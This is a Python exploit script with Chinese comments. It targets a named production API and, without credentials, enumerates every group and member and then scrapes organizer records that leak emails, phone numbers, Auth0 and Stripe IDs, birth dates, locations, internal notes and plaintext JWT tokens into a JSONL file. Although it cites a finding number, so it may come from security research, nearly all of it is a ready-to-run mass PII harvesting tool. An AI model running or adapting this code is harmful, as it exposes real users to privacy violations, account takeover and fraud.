#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Hank / apollo.gethank.com —— 生产 Rails JSON API 未授权 PII 收割链

三步，全程零凭据：
  1) GET /groups?page=N&per_page=10                     -> 全部 group UUID（263 组）
  2) GET /groups/{gid}/users?page=N&per_page=10         -> 成员 user UUID（单组可达 3758 人）
  3) GET /users/{uuid}/experiences?limit=50&page=N
       results[].organizer / results[].experience.organizer 使用完整(admin)序列化器
       -> email / phone / auth0_id / stripe_id / dob / zipcode / lat / long /
          tier / internal_notes / 明文 stream_token(JWT)

finding: task#31 / 1289  (unauthorized / BOLA + serializer over-exposure)
关联：KB 842（生产 /groups/{gid}/experiences）、KB 861（staging 同路由）

前置：HTTPS 可达 apollo.gethank.com；无需 Cookie / Token / 账号。
本机有 TUN / fake-IP / 全局代理时脚本会强制直连（空 ProxyHandler），不要用环境代理。

用法：
  python apollo_users_experiences_uuid_enum_pii.py --user-id <uuid>
  python apollo_users_experiences_uuid_enum_pii.py --group-id <gid> --users-pages 3
  python apollo_users_experiences_uuid_enum_pii.py --full --out pii.jsonl
"""

import argparse
import json
import sys
import time
import urllib.error
import urllib.request

BASE = "https://apollo.gethank.com"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

# 强制直连：忽略环境变量 HTTP(S)_PROXY / TUN，避免结论被代理污染
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))

# organizer 上属于「完整(admin)序列化器」才有的字段
SENSITIVE = ("email", "phone", "auth0_id", "stripe_id", "dob", "zipcode",
             "primary_address", "internal_notes", "lat", "long",
             "tier", "stream_token", "admin", "zendesk_id", "is_ambassador")


def jget(path, timeout=30):
    req = urllib.request.Request(
        BASE + path,
        headers={"User-Agent": UA, "Accept": "application/json"})
    try:
        with OPENER.open(req, timeout=timeout) as r:
            return r.status, json.loads(r.read().decode("utf-8", "replace"))
    except urllib.error.HTTPError as e:
        return e.code, None


def list_groups(page=1, per_page=10):
    return jget("/groups?page=%d&per_page=%d" % (page, per_page))


def group_users(gid, page=1, per_page=10):
    return jget("/groups/%s/users?page=%d&per_page=%d" % (gid, page, per_page))


def user_experiences(uid, page=1, limit=50):
    return jget("/users/%s/experiences?limit=%d&page=%d" % (uid, limit, page))


def user_public(uid):
    return jget("/users/%s" % uid)


def pick_org(row):
    """兼容 results[].organizer 与 results[].experience.organizer 两种结构"""
    if not isinstance(row, dict):
        return {}
    org = row.get("organizer")
    if isinstance(org, dict) and org.get("id"):
        return org
    exp = row.get("experience") or {}
    org = exp.get("organizer") or {}
    return org if isinstance(org, dict) else {}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--user-id", help="只打这一个 user uuid（单点确认）")
    ap.add_argument("--group-id", help="只从这个 group 枚举成员")
    ap.add_argument("--users-pages", type=int, default=1,
                    help="每个 group 翻几页成员（--full 时请按 metadata 自行调大）")
    ap.add_argument("--per-page", type=int, default=10,
                    help="/groups/{gid}/users 每页条数，服务端默认 10，超限会被截断")
    ap.add_argument("--pages", type=int, default=1, help="每个 user 的 experiences 翻页数")
    ap.add_argument("--limit", type=int, default=50,
                    help="/users/{uuid}/experiences 每页条数，服务端上限 50")
    ap.add_argument("--full", action="store_true",
                    help="枚举全部 group 的全部成员并逐个打")
    ap.add_argument("--out", default="pii.jsonl")
    ap.add_argument("--delay", type=float, default=0.5)
    args = ap.parse_args()

    bag, seen_org, seen_email = [], set(), set()

    def grab(org, src_uid):
        if not isinstance(org, dict) or not org.get("id"):
            return
        oid = org["id"]
        email = org.get("email")
        if oid in seen_org or (email and email in seen_email):
            return
        seen_org.add(oid)
        if email:
            seen_email.add(email)
        rec = {"source_user": src_uid}
        rec.update({k: org.get(k) for k in SENSITIVE if k in org})
        bag.append(rec)

    # ---------- 步骤 0：单点模式先做阴性对照 ----------
    if args.user_id:
        st, pub = user_public(args.user_id)
        if st == 200 and isinstance(pub, dict):
            leaked = [k for k in ("email", "phone", "auth0_id", "stripe_id",
                                  "stream_token") if pub.get(k)]
            print("[i] 阴性对照 GET /users/%s -> 200, 敏感字段=%s（应为空）"
                  % (args.user_id, leaked or "无"))

    # ---------- 步骤 1+2：拿 user uuid ----------
    uuids = []
    if args.user_id:
        uuids = [args.user_id]
    else:
        st, data = list_groups(1, 10)
        if st != 200 or not isinstance(data, dict) or "results" not in data:
            sys.exit("[-] /groups 基线失败 HTTP %s（检查是否被代理改写/目标已加鉴权）" % st)

        total_groups = (data.get("metadata") or {}).get("total_count", 0)
        gids = [g["id"] for g in data["results"]]
        if args.group_id:
            gids = [args.group_id]
        elif args.full:
            page = 2
            while len(gids) < total_groups:
                st, data = list_groups(page, 10)
                if st != 200 or not isinstance(data, dict) or not data.get("results"):
                    break
                gids += [g["id"] for g in data["results"]]
                page += 1
                time.sleep(args.delay)

        print("[+] /groups 未授权可读：total_count=%s，本次处理 %d 组"
              % (total_groups, len(gids)))

        for i, gid in enumerate(gids, 1):
            for p in range(1, args.users_pages + 1):
                st, d = group_users(gid, p, args.per_page)
                if st != 200 or not isinstance(d, dict):
                    break
                rows = d.get("results") or []
                for row in rows:
                    uid = row.get("id")
                    if uid and uid not in uuids:
                        uuids.append(uid)
                if len(rows) < args.per_page:
                    break
                time.sleep(args.delay)
            if i % 10 == 0:
                print("[+] 组 %d/%d，累计 uuid=%d" % (i, len(gids), len(uuids)))

        print("[+] 待探测 user uuid：%d" % len(uuids))

    # ---------- 步骤 3：核心泄露点 ----------
    for i, uid in enumerate(uuids, 1):
        rows_all = []
        for p in range(1, args.pages + 1):
            try:
                st, d = user_experiences(uid, p, args.limit)
            except Exception as e:
                print("[-] %s: %s" % (uid, e))
                break
            if st != 200 or not isinstance(d, dict):
                break
            rows = d.get("results") or []
            rows_all += rows
            if len(rows) < args.limit:
                break
            time.sleep(args.delay)

        before = len(bag)
        for row in rows_all:
            grab(pick_org(row), uid)
        if len(bag) > before:
            print("[+] %s -> %d 条活动，新增 organizer %d"
                  % (uid, len(rows_all), len(bag) - before))
        if i % 20 == 0:
            print("[+] probed=%d unique_org=%d unique_email=%d"
                  % (i, len(seen_org), len(seen_email)))

    with open(args.out, "w", encoding="utf-8") as f:
        for rec in bag:
            f.write(json.dumps(rec, ensure_ascii=False) + "\n")

    phones = {r.get("phone") for r in bag if r.get("phone")}
    print("[+] DONE orgs=%d unique_email=%d unique_phone=%d -> %s"
          % (len(seen_org), len(seen_email), len(phones), args.out))
    print("[i] 判据：organizer 出现 email/phone/auth0_id/stripe_id/stream_token 任一即命中")
    print("[i] 阴性对照：GET /users/{uuid} 与 GET /experiences/{id} 的 organizer 只有 public 字段")
    print("[i] stream_token 是明文 JWT，落盘/汇报前必须脱敏")


if __name__ == "__main__":
    main()